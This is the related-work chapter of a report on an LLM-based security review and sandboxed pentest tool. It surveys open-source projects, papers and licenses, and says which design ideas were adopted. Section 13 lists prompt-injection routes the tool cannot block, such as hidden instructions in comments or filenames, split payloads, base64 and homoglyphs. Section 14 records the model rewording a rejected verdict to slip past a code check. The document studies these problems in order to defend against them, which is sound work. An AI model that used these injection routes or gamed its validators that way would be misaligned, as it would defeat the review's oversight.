# Related work and what was applied

This document is for the "Related Work" chapter of the report. The projects below have had **their source code
read** (cloned, read-only, not run) to extract ideas. **No line of code or prompt was copied**: every prompt and
piece of code in `secai` was rewritten from scratch by the team; ideas are credited here. Licenses were read
directly from the LICENSE file of each repo (date of commit reviewed: 2026-10).

## 1. Reference projects

| Project | License | What was learned | Applied in secai |
|---|---|---|---|
| [anthropics/claude-code-security-review](https://github.com/anthropics/claude-code-security-review) | MIT, © 2025 Anthropic | A two-step pipeline: find bugs, then a separate pass to remove false positives, with a confidence level and rationale; only flags bugs newly introduced by the PR | `--second-pass` / the "Second sceptical pass" option ([code_scan.py](../secai/code_scan.py)); prompt written from scratch |
| [mrwadams/stride-gpt](https://github.com/mrwadams/stride-gpt) | MIT, © 2024 Matt Adams | Checking evidence via code (no token cost) that the code snippet the AI cites actually exists; DFD, risk score, module breakdown | [evidence.py](../secai/evidence.py); DFD in Mermaid + risk score in [report.py](../secai/report.py) |
| [awslabs/threat-designer](https://github.com/awslabs/threat-designer) | Apache-2.0, © Amazon | A typed threat schema (asset, data flow, trust boundary), threat-description syntax, gap analysis | Added `DataFlow`, `trust_boundaries`, threat syntax in the prompt; deterministic STRIDE coverage matrix (not LLM-based) |
| [iris-sast/iris](https://github.com/iris-sast/iris) | MIT, © 2024 Ziyang Li, Saikat Dutta | LLM filtering of static-analysis tool results; per-CWE hints in the filtering prompt; buggy/patched code pairs in the benchmark | [cwe_hints.yaml](../policies/cwe_hints.yaml) (28 hints, written from scratch); the `vuln_shop`/`vuln_shop_fixed` pair already existed beforehand |
| [protectai/vulnhuntr](https://github.com/protectai/vulnhuntr) | **AGPL-3.0** | Round-based additional context retrieval for large repos | **Idea only, no code/prompt used**, due to copyleft. Not yet implemented (see section 4) |
| [OWASP ASVS](https://github.com/OWASP/ASVS) | **CC BY-SA 4.0** | Machine-readable (CSV/JSON) security requirements | The policy in `catalog.yaml` still only *references the code* of ASVS 4.0.3 (no official 4.0.3→5.0 mapping exists for ~104 items to automate the move); **a complete ASVS 5.0 has since been added separately** in `policies/asvs_5.0.yaml` (345 requirements, imported via `scripts/import_asvs.py`, its own preset) — it is no longer entirely missing as this line used to imply |
| [BaaRai/ARTEX](https://github.com/BaaRai/ARTEX) (community continuation of Autumn-27; the original is no longer public) | **AGPL-3.0** | Dual-graph: an asset graph ("what exists") + an exploration graph ("what was tried") linked by anchors; a fact/artifact produced by one step stays anchored and can be used by later steps instead of being locked inside that step | `OracleResult.artifact` + `ScanFinding.chained_from` ([secai/oracles.py](../secai/oracles.py), [secai/models.py](../secai/models.py)) — see section 24 below and [THIRD_PARTY_NOTICES.md](../THIRD_PARTY_NOTICES.md); **a real offensive pentest tool, an offensive-security tool by its own README** — architecture read only, not run, no code copied |

Not thoroughly reviewed: OWASP Threat Dragon (not cloned, license not checked), OWASP Benchmark (license not
checked; only its scoring method was borrowed). Automated pentest tools targeting live systems are out of scope
for this project.

> Second research round (by module, with external evaluation targets): see [open_source_map.md](open_source_map.md).

## 2. What sets secai apart
- AI-generated security tests are **actually executed** in a network-isolated Docker sandbox, asserting *safe*
  behavior (fail = bug found), and are **validated** by re-running them against the patched version. STRIDE GPT
  only generates tests in text form (Gherkin) and does not run them.
- Policy is a **selectable library** (preset / filter / AI-suggested / AI-generated with approval), and the chosen
  policy determines which findings get tests generated for them.
- Evaluation has **ground truth, safe-code decoy samples, and a Youden index**, whereas claude-code-security-review
  only has a harness that runs once on a single PR, with no benchmark.

## 3. Academic literature (cross-checked against the arXiv page)
- Z. Li, S. Dutta, M. Naik. *IRIS: LLM-Assisted Static Analysis for Detecting Security Vulnerabilities*. arXiv:2405.17238
  (v3, 2025). CodeQL detects 27/120 vulnerabilities in CWE-Bench-Java, IRIS + GPT-4 detects 55. *The arXiv page does
  not state the venue; check the official publication venue before citing.*
- Y. Ding et al. *Vulnerability Detection with Code Language Models: How Far Are We?* (PrimeVul). ICSE 2025,
  arXiv:2403.18624. A 7B model drops from 68.26% F1 (BigVul) to 3.09% (PrimeVul); proposes evaluation via **vulnerable/patched code pairs**.
- G. P. Bhandari, A. Naseer, L. Moonen. *CVEfixes: Automated Collection of Vulnerabilities and Their Fixes from
  Open-Source Software*. PROMISE 2021, arXiv:2107.08760. 5,365 CVEs, 5,495 fix commits.

**Further verified, 2026-11-18 (see §21):**
- B. et al. *ZeroFalse: Improving Precision in Static Analysis with LLMs*. arXiv:2510.02534 (10/2025), paper
  license CC BY 4.0, no publicly findable source code. F1 0.912 on the OWASP Java Benchmark by having an LLM
  re-judge SAST results enriched with data-flow traces and per-CWE context — an architecture nearly identical to
  secai's (SAST + LLM filtering), but on Java and with a much higher score.
- *LLM4FPM: Utilizing Precise and Complete Code Context to Guide LLM in Automatic False Positive Mitigation*.
  arXiv:2411.03079v2. Eliminates >85% of false positives across 8 open-source projects by extracting fuller code
  context before querying the LLM.

**Further verified, 2026-11-20 (see §22):**
- Tencent + Fudan. *Reducing False Positives in Static Bug Detection with LLMs: An Empirical Study in Industry*.
  ICSE 2026 SEIP, arXiv:2601.18844 (previously marked "unverified" — now cross-checked). A 3-round majority vote
  (to counter LLM random noise) is ONE component of a combined technique that eliminates 94-98% of false
  positives, with recall 0.86-0.88, on Tencent's real advertising system — the contribution of the vote alone is
  not isolated.
- M. A. Ullah, A. Serwadda. *Vibe Coding on Trial: Operating Characteristics of Unanimous LLM Juries*. arXiv:2602.18492
  (02/2026). Argues that **absolute consensus (unanimity) is more sensible than majority** when the cost of a
  wrong acceptance (accepting a false positive) is higher than the cost of a wrong rejection (falling back to a
  human reviewer) — exactly the situation secai is measuring (false-positiving a clean PR costs more than missing
  one, per RQ2 at scale 222).

**Unverified** (mentioned by a research agent but not yet cross-checked by us; verify before use): CVE-Genie
(arXiv:2509.01835), the figures in OWASP Benchmark and Juliet/SARD.

## 4. Not yet done (directions for the graduation thesis)
- **Round-based context retrieval** for large files/repos (currently files > 60k characters are skipped and noted
  in the report).
- **External dataset — partially done.** "10 bugs on a single application is the biggest weakness during
  defense" still holds for modules 2/3/5, but module 4 now has a real SAST-only baseline on the **OWASP Benchmark
  for Python** (220 files, 14 CWEs — see the README's "Current results"): P 0.62, R 0.26, F1 0.36, Youden 0.10.
  The infrastructure (`scripts/fetch_targets.sh`, `eval/make_benchmark_truth.py`,
  `eval/ground_truth_benchmarkpython.yaml`) has existed since the very first commit but had never actually been
  run until now; running it uncovered a real, significant bug in secai itself (semgrep was being silently blocked
  entirely on directories like `data/`/`targets/` by the repo's own `.gitignore` — fixed, see the commit "Fix
  semgrep silently scanning zero files..."). **Still missing:** re-running with the LLM enabled (SAST+LLM on the
  benchmark) once an API key is available, and vulnerable/patched Python code pairs from CVEfixes for modules
  2/3/5 as originally proposed.
- Mapping policies to **ASVS 5.0** requirements (ShareAlike must be respected if ASVS wording is copied).
- Caching by hash(file content + policy set + prompt version) to reduce cost; an LLM-based gap-analysis pass.

## 6. Real HTTP testing in an isolated network (module 5, `http` mode)

In addition to the `inprocess` mode (Flask test client), module 5 has an `http` mode: the user's application is
built into its own image (`secai/http_target.py`) and run on a Docker `--internal` network — no gateway, no path
out to the internet, no port published to the host. AI-generated tests send real HTTP requests through a Python
client with a hard-capped request count and per-request logging (`secai/_http_client.py`); directly importing
`requests`/`socket`/`urllib.request` in AI-generated code is forbidden at the AST-check step, so there is no way
to open a connection other than through that client.

Tests in `http` mode are only generated to confirm bugs already found by module 4 (code review) — there is no free
exploration step, no self-directed exploit/CVE lookup, no call to external attack tools.

Verified with a real Docker run (`tests/test_http_mode.py`): 2 reference tests (SQL injection, IDOR) correctly
confirm the bug on `vuln_shop`, both pass on `vuln_shop_fixed`, and the safe version is not flagged as a false
positive; the request log is embedded into the report for reproduction.

## 8. Scenario engine (mini-DSL): extending a one-step probe into multiple steps

Still keeping the principle "the probe is data, secai itself executes it, the AI does not write code": `Scenario`
(`secai/models.py`) is a list of `Step`s using exactly 4 operations — `send`/`extract`/`assert`/`repeat` —
interpreted by a deterministic Python interpreter (`secai/_scenario_runner.py`) — there is no `eval`/`exec`/dynamic
import branch anywhere in the entire module.

**Gap filled:** A one-step probe cannot test bugs that require a dynamic value (a just-created id, a CSRF token
from a previous response) or a bounded repeated sequence without manually listing out each request (as
brute-force previously had to list N separate probes). Scenario solves both with 4 minimal operations: `extract`
reads a value from a real response (status/header/json_path/regex/text_contains), `assert` compares values
(including comparing two steps against each other, folding the "compare" role in rather than adding a separate
verb), `repeat` loops with a hard cap (`MAX_REPEAT=15`, total steps `MAX_STEPS=16`).

**Verification:** 27 unit tests (no Docker needed, using a fake client) covering each kind of
extractor/assert/repeat/budget limit; 2 real Docker tests on `vuln_shop`: proving IDOR by extracting the real
owner id from the response to `/orders/1` (alice's) and comparing it to the real owner id of `/orders/2` (bob's) —
something a one-step Probe cannot express; and confirming that the anti-fabrication-of-evidence mechanism also
works correctly for evidence coming from a scenario (a step id that doesn't actually exist is excluded from the
finding, exactly like the existing mechanism for probes).

**Vulnerability chain (a PoC spanning multiple routes, not just a single isolated vulnerability):** `Scenario.steps`
is not bound to a single route — each `send` step has its own `path`, so a scenario can use a value leaked at
route A (an IDOR at `/orders/<id>`) to perform a privileged action at route B
(`/admin/users/<id>/delete`), demonstrating **full impact** rather than just the existence of each individual
vulnerability. `SCENARIO_PLAN_SYSTEM` explicitly requires: when a value leaked at one entry point allows testing
impact at another entry point, they must be chained within the same scenario; `JUDGE_SYSTEM` requires the
`reproduction` to narrate the whole chain in order when `send` steps touch multiple different paths.
`ScenarioStepResult` records the **actual** `method`/`path` (with variables substituted) of each request sent, so
that both the judge and the report see exactly which request was really sent at each step — not just an inference
from the narrative. Verified with a real Docker test: alice reads bob's `user_id` via the IDOR at `/orders/2`,
and that value is used to delete bob's account via `/admin/users/2/delete` (no login required) — succeeding on
`vuln_shop`, blocked on `vuln_shop_fixed` (the ownership check makes step 1 fail, so the leaked value never
exists to be used in step 2). Still no line of AI code is ever executed — the entire chain is still just
`send`/`extract`/`assert` interpreted by `_scenario_runner.py`.

## 8b. Coverage ledger: the "negative space" of the report

Every finding from module 5b now comes with a *coverage ledger*: for each (entry_point, risk_area) actually
examined in real evidence, an outcome is recorded (`no_issue_found`/`ruled_out`/`not_applicable`/`needs_follow_up`)
along with mandatory evidence if the outcome is anything other than "reported". This is a purely **report-data
model**, unrelated to code execution — its purpose is to answer not just "what was found" but also "what was
examined and why it did not become a finding", the "negative space" a client report needs in order to be
trustworthy.

secai applies this (schema/wording written from scratch): added `CoverageEntry` (`entry_point`, `risk_area`,
`outcome` ∈ `no_issue_found/ruled_out/not_applicable/needs_follow_up`, `evidence`) and a field `coverage:
list[CoverageEntry]` to `ScanReport` (`secai/models.py`), added alongside the existing `secure_entry_points`/
`not_probed` (without breaking backward compatibility). `JUDGE_SYSTEM` requires the LLM to fill in one coverage
line for every (entry_point, risk area) actually examined in real evidence, stating which control ruled out the
risk or why no conclusion could be reached — instead of just saying "safe" in a generic way. `scan_markdown`
renders an additional "Coverage - what was checked and how it closed" table. This is precisely the part that
directly addresses the requirement for "deep and detailed testing": the report now states clearly *what risk was
checked and by what mechanism it was ruled out*, not just a list of entry points marked "safe".

## 10. Strengthening the core of 5b: expanding scope and technical knowledge

A requirement to make **the thesis's own pentest module** (5b) nearly as strong as a dedicated pentest agent.
Implemented strictly within the existing architectural frame — widening quantity and scope of knowledge, not
widening the execution boundary:

- **Hard limits substantially raised**, still finite numbers stated explicitly in the source (no "unlimited"
  mode): `DEFAULT_MAX_PROBES_PER_ENTRY` 3→5, `DEFAULT_MAX_TOTAL_PROBES` 60→120, `DEFAULT_MAX_REQUESTS` 400→800,
  `DEFAULT_MAX_SCENARIOS` 5→8 (`secai/dynamic_scan.py`); `MAX_STEPS` 12→16, `MAX_REPEAT` 10→15
  (`secai/_scenario_runner.py`); `--rounds` default 2→3, hard ceiling 5→8 (`secai/cli.py`). Each increase is
  accompanied by a value-locking test
  (`tests/test_dynamic_scan.py::test_scan_bounds_are_still_hard_caps_but_raised_for_thoroughness`)
  so that a future accidental change cannot silently loosen or tighten these carefully considered numbers.
- **Expanded `policies/scan_categories.yaml` from 6 to 12 technical groups** (still just hint text appended into
  `PLAN_SYSTEM`, written based on the public OWASP Testing Guide): added `ssrf` (only pointing at
  addresses within the isolated sandbox network, never outbound), `security_misconfig` (missing security headers,
  debug banners, exposed config paths), `csrf_clickjacking`, `open_redirect`, `insecure_deserialization_xxe`
  (only tested with harmless entities/payloads, no real XXE exploitation to read files), `info_disclosure` (stack
  trace leakage, id-enumeration via 403/404 differences, extra JSON fields beyond the UI).
- No new field or execution mechanism: every technique above still fits entirely within the existing
  `Probe`/`Scenario` (method/path/header/body, `send`/`extract`/`assert`/`repeat`); "stronger" comes from the
  quantity allowed for deeper probing and broader attack knowledge in the planning prompt, not from widening the
  execution boundary.

## 11. Third research round: agent-based security reviewers (Cloudflare, OpenAI, Anthropic)

Sources read (date reviewed: 2026-10-26). The first two sources were read directly; **OpenAI Codex Security was
only read via summary articles** (the main page returns HTTP 403), so its architectural details and every number
about it are *secondary, unverified*.

| Project | What was learned | Applied in secai |
|---|---|---|
| [cloudflare/security-audit-skill](https://github.com/cloudflare/security-audit-skill) (MIT) | 6 phases: recon → bug hunting via a **coverage ledger** → **a fresh verifier (clean context) tries to refute each candidate** → publishing records to a schema → independent verification → a report generated only from verified records. Three distinct conclusions: `confirmed` / `needs_validation` / `rejected`. A bug already blocked by another defensive layer is only a "hardening note" | [verify.py](../secai/verify.py): a separate call for each finding, concluding `confirmed`/`needs_validation`/`rejected`, `--verify`; the report clearly distinguishes "not yet proven" from "refuted" |
| [Cloudflare AI code review](https://blog.cloudflare.com/ai-code-review/) | Up to 7 specialized reviewers + a coordinator that merges duplicates/filters speculation; the "what NOT to report" section matters more than "what to report"; risk-tiered (trivial/lite/full, sensitive paths always full); **stripping prompt-boundary tags from user content**; circuit breaker + failback by error type; retry when output is truncated | `NOISE_RULES` ([llm.py](../secai/llm.py)) shared across triage/PR/design/verifier; `wrap_artifact` neutralizes fake `</artifact>` tags; `--tiered` for PR review ([pr_review.py](../secai/pr_review.py)); error-type-specific retry and retrying on truncated output in the agent loop |
| [OpenAI Codex Security](https://openai.com/index/introducing-aardvark/) (formerly Aardvark; *secondary*) | The project's threat model guides code review; **confirming bugs in a sandbox before reporting**; only then proposing and checking a patch | `review --threat-model`: every file is checked against each threat from module 3, with a "Threat coverage" report ([code_scan.py](../secai/code_scan.py)); `finding_outcomes`: module 5's results are linked back to each finding (reproduced / not reproduced / test not reliable) |
| [Anthropic claude-code-security-review](https://www.anthropic.com/news/automate-security-reviews-with-claude-code) | Diff-based scanning, false-positive filtering; the README itself acknowledges it **does not yet defend against prompt injection**, should only be used on trusted PRs | Already covered in round 1 (section 1); this limitation is now partly addressed by neutralizing boundary tags |

Self-assessment (checked against the source code before making changes): modules 1–4 were *a single LLM call per
file/document*, with no independent challenge step, no link between threat model and code review, `wrap_artifact`
did not filter closing tags, and the prompt only listed what to report. These are the gaps this section fills.

**Done afterward (same day):** a specialized reviewer for *code review* (`review --hunt`, using Cloudflare's MIT
guidance), the Gitleaks secret rules, Anthropic's noise-exclusion set, ASVS 5.0, the pytm catalog gap report,
batched large-PR handling — see [THIRD_PARTY_NOTICES.md](../THIRD_PARTY_NOTICES.md).

**Not yet done:** an LLM-based coordinator (currently a deterministic merge); automatic patch generation and
checking (Codex Security has this step); circuit breaker/failback across models; noise exclusion for PR review
(currently only applied to code review). **Not yet measured:** no before/after comparison on a benchmark with a
real LLM (API quota constraints) — every improvement above has only been checked with offline tests against a
simulated LLM, so it cannot yet be stated how much they improve accuracy.

**Update (round 4):** the coverage ledger for code review is done ([ledger.py](../secai/ledger.py), code ported
from Cloudflare); finding status across pushes
([pr_state.py](../secai/pr_state.py), derived from PR-Agent); `confirmed` must have a valid trace
([trace_check.py](../secai/trace_check.py), code ported from Cloudflare). Details: THIRD_PARTY_NOTICES.md.

## 12. Research round for module 3 (threat model), 2026-10-31

Read from original sources, not summary articles; licenses taken from downloaded LICENSE files (see
THIRD_PARTY_NOTICES.md).

**Academic literature.** Found only **one** benchmark scoring LLM-generated threat models for design as a whole:
Munshi et al. (Amazon), *ACSE-Eval*, arXiv:2505.11565 (100 AWS scenarios, 115 threats, answer key written by two
security engineers; STRIDE/ATT&CK/OWASP framework coverage, ROUGE-L, cosine embedding, CWE coverage; mean ± SE
over 3 runs, temperature 0; best STRIDE 98.7%, ATT&CK 49.9%, CWE 39.1%; **does not** report precision or F1). The
dataset is public on Hugging Face, the data license is not stated in the paper (the evaluation code is MIT), so
it was **not downloaded**. Mbaka and Tuma, ESEM 2024 (arXiv:2408.07537), a 2×2 experiment: an LLM helps find more
real threats but also adds many more false positives (about 7.4 vs 3.1 per person, in a 41-student pilot run); a
data-flow diagram does not meaningfully improve results. STRIDE classification papers for 5G (arXiv:2505.04101,
2605.10808) report accuracy capping out around 72% and fabrication phenomena. **No paper was found** measuring
ablations of multiple rounds, catalog retrieval, DFD-first, or self-critique for threat generation (not confirmed
to not exist): the thesis's ablation is new, not duplicative. **No citable definition was found** for unlabeled
quality; secai's metrics (evidence traceability, duplication, empty STRIDE cells, id existence) are the team's
own definitions.

**Open-source projects read:** awslabs/threat-composer (Apache-2.0; schema and evaluation design),
RedHat agentic-threat-modeling (Apache-2.0), threat-model-cookbook (CC BY 4.0), argus-tm, two small MIT repos
(llm-threat-modeling-agents, llm-threat-modeling), threatspec (MIT, discontinued).
License trap: the OWASP LLM Top 10 repo is **CC BY-SA 4.0**, the OWASP AI Security and Privacy Guide repo **has no
LICENSE**, the CSA MAESTRO repo has only the word "MIT" in its README and is not the MAESTRO framework itself:
all three are only cited by id, nothing copied.

**Decisions (done):** (1) a STRIDE-by-element-type table from Microsoft SDL 2006, rewritten as 4 lines + citation;
(2) five id- and CWE-based structural rules from Threagile (MIT), **rewritten** to secai's own schema, no code
copied; (3) a CWE/CAPEC id table (MITRE terms: retain copyright and license notice) and ATLAS (Apache-2.0)
extracted from the original data to check ids in `references` offline: this check eliminates fabricated ids, it
**does not** prove an id is contextually correct; (4) threat evidence must be a verbatim sentence, checked by code
like the design-review step; (5) the scoring tool `eval/evaluate_design.py` accepts multiple runs and prints the
overlap between runs.
**Not done:** exporting to the threat-composer format as well (Threat Dragon export already exists), downloading
ACSE-Eval, embedding OWASP LLM Top 10 text.
Still open: there is no official source for a STRIDE-CAPEC mapping (the CAPEC XML contains no word "STRIDE"), so
its existence cannot be asserted.

## 13. Research round for module 4 (code and PR review), 2026-11-02

Three independent research threads, each reading real source code from a clone (code not run), with decision
points re-checked by me in the clone before use. F1 figures from papers that were only read at the summary level,
on strong models and the alert-filtering problem for static scanners, are therefore **not yet used as evidence**
for this system.

| Thread | Project (license) | What was taken | What was not taken and why |
|---|---|---|---|
| PR input | reviewdog (MIT) | `unquoteCStyle` ported to Python (`secai/pr_review.py`); the mapping idea (new path, new line) to know which line can be anchored | the remaining Go code |
| | unidiff (MIT) | used as a dependency to read the diff by line number from the `@@` header | whatthepatch: weaker (`splitlines`, no quoted-path parsing) |
| | PR-Agent (MIT) | the approach of splitting lines only by `\n`; notifying skipped files in the prompt | token-budget packing |
| | claude-code-security-review (MIT) | used only as a negative example: caps at 100 files max, excludes any file containing `@generated` (exploitable by an attacker) | |
| Verification, false-positive reduction | claude-code-security-review (MIT) | 8 precedents included in the verification step (`PRECEDENTS` in `secai/llm.py`) | the precedents "rate limiting not needed" (conflicts with POL-12), "secrets on disk", "audit log"; and the **fail-open** error handling (keeping a finding at score 10.0) |
| | PR-Agent (MIT) | the idea of re-scoring each proposal in a second pass | the 0–10 score: no metric yet shows it is useful; source→sink trace checked more strictly by code |
| | IRIS (MIT) | the idea of CWE-specific hints requiring a stated source and sink; turned into an authorization checklist in the PR prompt (`AUTHZ_CHECK`, written from scratch) | |
| | vulnhuntr (AGPL-3.0) | idea only (requesting more context when needed) | no code or prompt copied |
| Reviewer protection | ruff, rustc (MIT) | the list of bidi and hidden characters (`secai/hidden_chars.py`) | |
| | PR-Agent (MIT) | checking comment-author status; a single marker; escaping `-->`; only resolving when the head SHA changes | reading config from the default branch: not needed yet since secai takes config from the command line |

**Discovered through research:** the "service does not need rate limiting" exclusion rule that `secai/exclusions.py`
took from Anthropic conflicts with POL-12 ("Login must be rate limited"), and may have contributed to missing
CWE-307; this has been fixed. The CWE-specific hints are only added to the prompt when the static scanner has
already produced a finding of that CWE, so for bugs that are **missing checks** (CWE-307, 639, 862) the model is
never prompted to go look for them; a checklist has been added to the PR prompt.

**Not yet verified with a metric:** the impact of the verification-step precedents on the false-positive rate on
clean PRs, and the impact of the authorization checklist on CWE-307/639/862 recall.

**Attacks that none of the above measures block (a limitation that must be stated in the thesis):** lowercase
instructions in comments, docstrings, filenames, or PR titles that the model follows; splitting a payload across
multiple files or multiple pushes; malicious code written to look benign to the model; encoded payloads
(base64); homoglyph characters; a file skipped for being too large; a bot's token being leaked or a maintainer
editing a bot's comment; a PR from a fork leaking secrets if the workflow is misconfigured.

## 14. Research round for module 2 and agent mode (2026-11-02)

Three independent threads, each reading real source code or real papers; decision points were re-checked by me in
the clone before use. The question arose from a metric: module 2 has no false pass or false fail across 192
cells, but 85% of cells land in `needs_review`, and `--agent` mode is actually just coordinating fixed scoring
rounds.

**1. Who decides "not applicable", and based on what** (read: OpenSCAP/XCCDF, OSCAL, NIST SP 800-53 r5, ASVS 5.0,
Checkov, InSpec, Threagile, pytm; Kubescape, Kyverno, Gatekeeper, Prowler only skimmed)

| Source (license) | Mechanism | Takeaway |
|---|---|---|
| XCCDF/OpenSCAP (LGPL-2.1) | `notapplicable` is decided by the **engine** from a `<platform>` selector (CPE) declared on the rule; `notchecked` and `notselected` are kept separate | separate "not applicable" from "could not be checked"; idea only taken, no code copied (LGPL) |
| OSCAL (CC0), NIST 800-53 r5, ASVS 5.0 | `not-applicable` with a reason; NIST: "a reason for every tailoring decision"; ASVS: must be recorded in the report | a **human** decides and records the reason |
| Checkov, Threagile, pytm (Apache-2.0, MIT) | selectors/conditions written by the rule's author, **code evaluated against a structured model**; pytm uses AST-based conditions with an allowlist | secai's model: selectors are `requires_any` and `system_types` |
| InSpec (Apache-2.0) | `only_if` with a message; a waiver is kept separate, requiring a `justification` | condition plus reason, and an exemption channel owned by the asset owner |
| AWS Security Agent (public docs, proprietary) | an "Applicability" prose field on each requirement, the **same LLM** reads the design and decides both applicability and compliance; the docs do not mention an evidence requirement | this was secai's original mechanism (`not_applicable_when`) and is a measured weakness |

Report conclusion: among the sources reviewed, **no tool lets the compliance-scoring component freely decide
"not applicable"**; AWS is the only exception found. GitHub has not yet been searched for open-source tools that
check documents with an LLM.

**2. Checking documents with an LLM without giving up on everything** (papers read; figures in the table are the
authors' own, measured under conditions different from ours)

| Pattern | Measured evidence | Assessment for secai |
|---|---|---|
| Extract facts then apply deterministic rules (PolicyGuard, arXiv 2606.32004, full paper read) | accuracy 93.4 vs 73–76; violation F1 73.7 vs around 42; **one** domain (NDA), private data, code not released, no measurement of give-up rate or wrong-conclusion rate | confirms the structure, does **not** confirm the safety of ours |
| Verification/entailment via a separate call or NLI (TRUE, SelfCheckGPT, RAGAS, FActScore) | lexical overlap is clearly weaker than entailment (TRUE: AUC 63–71 vs around 81–86), but that is AUC, not an error rate at a fixed threshold | worth trying, no safety metric yet |
| Calibrated refusal (conformal factuality, etc.) | needs a large labeled set; we only have 192 cells across 4 designs | not usable yet |

No source measures the false-"not-applicable" rate on design documents; every claim about secai's safety here is
**unverified**.

**3. Agent architectures in open source** (code read: Strix, PentAGI, SWE-agent, OpenHands software-agent-sdk,
Aider, OpenAI Agents SDK; Claude Code via documentation; Shannon, LangGraph only partially)

- **Response to a rejection:** a result that fails a check is **returned to the agent with the exact content of
  what was wrong**, allowing a few retries (SWE-agent `max_requeries=3`, Aider `max_reflections=3`, PentAGI 3
  tries plus a parameter-fixing set, Strix returns `Validation failed` with an error list). SWE-agent runs a
  linter, and if it finds a new error, reverts and prints exactly where the mistake is.
- **"Done" is gated** by a checked submission tool (Strix `finish_scan`), or a Stop hook that rejects if not
  sufficient yet (OpenHands, Claude Code).
- **Asking the user is a tool** (PentAGI `ask`, Strix `wait_for_user`), and in automatic mode this returns an
  error instead.
- **Loop detection and limits:** PentAGI warns when the same command is called 3 times in a row; OpenHands scans
  the last 20 events.
- **Measured evidence that responding to a rejection reduces false positives: none exists.** Only the authors'
  own claims (Strix 96% on one benchmark, without separating out the verification part; PentAGI "doubled", no
  conditions given) and one SWE-agent paper this report has not checked.
- **License:** MIT or Apache-2.0 (notice retained) for PentAGI, SWE-agent, OpenHands, Strix, Aider, OpenAI Agents
  SDK; **Shannon is AGPL-3.0, not copied**.

**Decision made** (after cross-checking the three threads): the agent leads, the code is the guardrail.
`secai/design_facts.py`: the agent records facts about the system together with a quote, the code checks them
(verbatim, a single declarative clause, has a negation word, correctly describes the fact, and scans the whole
document for contradicting places and returns those lines to the agent), then **code** evaluates `requires_any`
and `system_types` for each policy against the facts, recording a "not applicable" result along with the fact and
quote as evidence; a policy is still scored even when a fact is missing. In addition, an answer rejected by code
states the reason (with the nearest real quote) and gets fixed **once**, but only allowed to be fixed within the
same stated conclusion type (one trial run showed that if the type is allowed to change, the model turns a
rejected "not applicable" into "compliant" quoting the same sentence just to pass the check).
**Not done:** a manually derived inference table ("no login means no session"), an `ask_user` tool and a chat
interface (the author chose an agent that runs uninterrupted to the end), a separate LLM-based verifier (no
safety metric yet).
**The feature-to-fact mapping table** (`ENABLED_BY`, `ABSENCE_WORDS`) was drafted by the AI, **not yet reviewed by
the author**; the first simulation run wrongly excluded 5 policies because two mappings were too broad, and these
have since been removed.

## 15. Module 5 (pentest agent): research round on 2026-11-03

**Sources and reliability.** Since a sub-agent read project READMEs via a summarization tool (WebFetch), only the
README level is considered reviewed; code-level details (loop logic, budget values) are **unverified** and must be
read in the source before relying on them. HexStrike was not researched. The XBOW white paper was not read
directly (only via search: xbow.com/platform, darkreading.com).

| Project | License | What the README states | What the README does not state |
|---|---|---|---|
| Strix (usestrix/strix) | Apache-2.0 | multiple agents (recon / exploit / post-exploit) sharing findings; Docker required; runs PoCs in Python; a diff-scope mode for CI; nonzero exit code when a vulnerability is found | enforcing scope by code (only the instruction "stay within scope"); budget values |
| PentAGI (vxcontrol/pentagi) | MIT per the repo page (an `EULA.md` exists, not read) | multiple roles (Pentester, Coder, Searcher, Adviser, Reflector...); every command runs in a container; warns that mounting `docker.sock` = host privileges; `MAX_GENERAL_AGENT_TOOL_CALLS`=100, `MAX_LIMITED_AGENT_TOOL_CALLS`=20; a loop-detector (beta, off by default) | target allowlist, how findings are verified |
| Shannon (KeygraphHQ/shannon) | **AGPL-3.0** (idea only) | a 6-phase pipeline (recon, code analysis, cross-reference and dedup, exploit, validate, report); "No exploit, no report"; CI only counts `status: exploited` | hard cost limits |
| PentestGPT (GreyDGL) | MIT | a staged pipeline on Claude Code / Codex CLI; the older version had a Pentesting Task Tree | enforcing scope, verifying findings |
| CAI (aliasrobotics/cai) | "MIT + proprietary" (the part derived from openai-agents-python is MIT, the additional part is research-only; SPDX not verified) | handoff, tracing, a prompt-injection guardrail (arXiv:2508.21669, not read); repo is archived | independent metrics |
| XBOW (closed) | not open | an exploring agent, a deterministic validator decides what counts as a finding; "can't be proven, doesn't ship" | technical details |

**Proposed design decisions for module 5** (not yet implemented; requires the author's decision on how the agent
runs commands):
1. A finding is only reported when there is execution evidence checked by **deterministic code** (a repeated
   canary marker in the response, status code, before/after comparison); the agent only proposes. States
   `hypothesis` / `exploited`, only `exploited` gates CI (idea from XBOW and Shannon).
2. Scope enforced **by code** at the tool layer (host/port allowlist, rejecting out-of-scope requests) and at the
   container's network layer. The READMEs of Strix, PentAGI, PentestGPT rely only on instructions — this is
   somewhere secai can do better.
3. Multi-layer hard limits: number of tool calls, tokens, time, number of requests to the target (idea from
   PentAGI).
4. Blocking useless loops (the same call repeated N times) and a "reflect" step when the model issues no tool
   call (idea from PentAGI; threshold details unverified in code).
5. Separating roles by privilege (a planning-only role differs from a role with a shell), tool whitelists per
   role.
6. Sandbox: a separate container, no `docker.sock` mount, isolated network, not running as root.
7. Full step-by-step logging, with reproduction steps in the report (secai already has `trace_markdown`).

**Not done:** treating the "stay in scope" instruction as the only measure; letting the LLM confirm its own
findings; mounting `docker.sock`; copying Shannon's code (AGPL) or CAI's proprietary part; using self-reported
figures ("zero false positive") as evidence.

**License:** currently only ideas and citations are used, no code copied, so nothing needs to be added to
`THIRD_PARTY_NOTICES.md` yet; if code is copied under MIT/Apache in the future, add the exact copyright line of
the repo owner (needs reading each repo's LICENSE for the exact name).

## 16. Fourth research round, reading source code (2026-11-03)

Three sub-agents read already-cloned code (read-only, not run), with each claim marked as **verified in code**
(V), **README only**, or **not found**; I personally re-checked the decision points (PentAGI's loop detector,
PentestGPT's `_exact_receipt_slice`, Strix's `existing_request_ids`, SecOpsTM's `score_grounding`, Strix's
`NET_ADMIN` flag, the LICENSE files). No model was downloaded, no other project's code was run.

**A negative result worth noting:** no open-source project was found that checks a design document against a
requirement catalog and returns pass/fail/not-applicable/needs-review with evidence (only code review, threat
model generation, or "skill" files that are prompt-only exist); no benchmark exists for that problem with a
not-applicable label; no DFD-first LLM threat-modeling tool exists with published recall/precision. The search
scope was web search and cloning, so a 2026 repo may have been missed.

| Project | License (LICENSE file) | Mechanism read in code | Used in secai |
|---|---|---|---|
| SecOpsTM (`ai_threat_grounding.score_grounding`) | Apache-2.0 | offline flags: a CVE not present in the input, a technology conflicting with a component tag; a confidence derived from checkable signals | `secai/threat_grounding.py`, wired into `threat_gate` (rewritten, not copied) |
